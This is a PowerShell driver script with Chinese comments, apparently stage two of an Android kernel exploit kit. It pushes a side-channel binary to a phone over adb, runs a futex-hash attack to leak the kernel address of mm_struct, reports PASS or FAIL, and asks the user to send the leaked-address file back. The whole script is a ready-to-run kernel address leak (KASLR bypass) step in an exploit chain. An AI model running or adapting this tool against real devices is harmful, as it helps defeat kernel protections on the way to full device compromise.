# 第 2 步：内核地址侧信道（只读，不会改动手机、不会重启、不会丢数据）
# 作用：用 futex 哈希侧信道算出当前进程 mm_struct 的内核线性映射地址
# 用法：手机用数据线连电脑 -> 打开“USB 调试”并允许本电脑调试 -> 双击本文件
param([string]$Serial = "", [int]$Collisions = 8)

$ErrorActionPreference = "Stop"
$kit  = Split-Path -Parent $MyInvocation.MyCommand.Path
$bin  = Join-Path $kit "probe\stage2_ks"
$outDir = Join-Path $kit "报告"
if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir | Out-Null }

function Say($t, $c = "White") { Write-Host $t -ForegroundColor $c }

$adb = (Get-Command adb -ErrorAction SilentlyContinue).Source
if (-not $adb) { foreach ($p in @("C:\Windows\system32\adb.exe", "$kit\adb.exe")) { if (Test-Path $p) { $adb = $p; break } } }
if (-not $adb) { Say "找不到 adb。请先安装 Android platform-tools 或把 adb.exe 放到本文件夹。" "Red"; exit 1 }

Say "正在查找手机..." Cyan
$devs = @(& $adb devices | Select-Object -Skip 1 | Where-Object { $_ -match "\sdevice$" })
if ($devs.Count -eq 0) {
  Say "没有发现手机。请解锁手机、检查数据线和 USB 调试授权后再试。" "Red"
  exit 1
}
if ($Serial -eq "") { $Serial = ($devs[0] -split "\s+")[0] }
Say ("发现设备: " + $Serial) Green

Say "正在运行内核地址侧信道（约 10~20 秒，期间手机可能会短暂发热/变卡）..." Cyan
& $adb -s $Serial push $bin /data/local/tmp/noh_stage2_ks | Out-Null
& $adb -s $Serial shell "chmod 755 /data/local/tmp/noh_stage2_ks; /data/local/tmp/noh_stage2_ks $Collisions >/data/local/tmp/noh_stage2_report.txt 2>&1" | Out-Null

$stamp = Get-Date -Format "yyyyMMdd_HHmmss"
$dst = Join-Path $outDir ("阶段2_KernelSnitch_" + $stamp + ".txt")
& $adb -s $Serial pull /data/local/tmp/noh_stage2_report.txt $dst | Out-Null
if (-not (Test-Path $dst)) { Say "没有取到结果文件，请把手机屏幕上的报错截图发回。" "Red"; exit 1 }

$lines = Get-Content -Path $dst -Encoding UTF8
Say ""
Say "================= 第 2 步结果 =================" Cyan
$lines | Where-Object { $_ -match "^\[\+\]|^\[-\]|^\[\*\] (stage2_ks|mm leaked|find_collisions|bruteforce)" } | ForEach-Object {
  if ($_ -match "^\[\+\]") { Say $_ Green }
  elseif ($_ -match "^\[-\]") { Say $_ Red }
  else { Say $_ Gray }
}
$ok = $lines | Where-Object { $_ -match "^\[\+\] mm_struct=" }
Say ""
if ($ok) {
  Say "结果: PASS（成功泄漏到内核地址）" Green
  Say "请把下面这个 txt 文件发回给我：$dst" Yellow
} else {
  Say "结果: FAIL（没有泄漏到地址，请把下面的 txt 发回给我分析）" Red
  Say "结果文件：$dst" Yellow
}
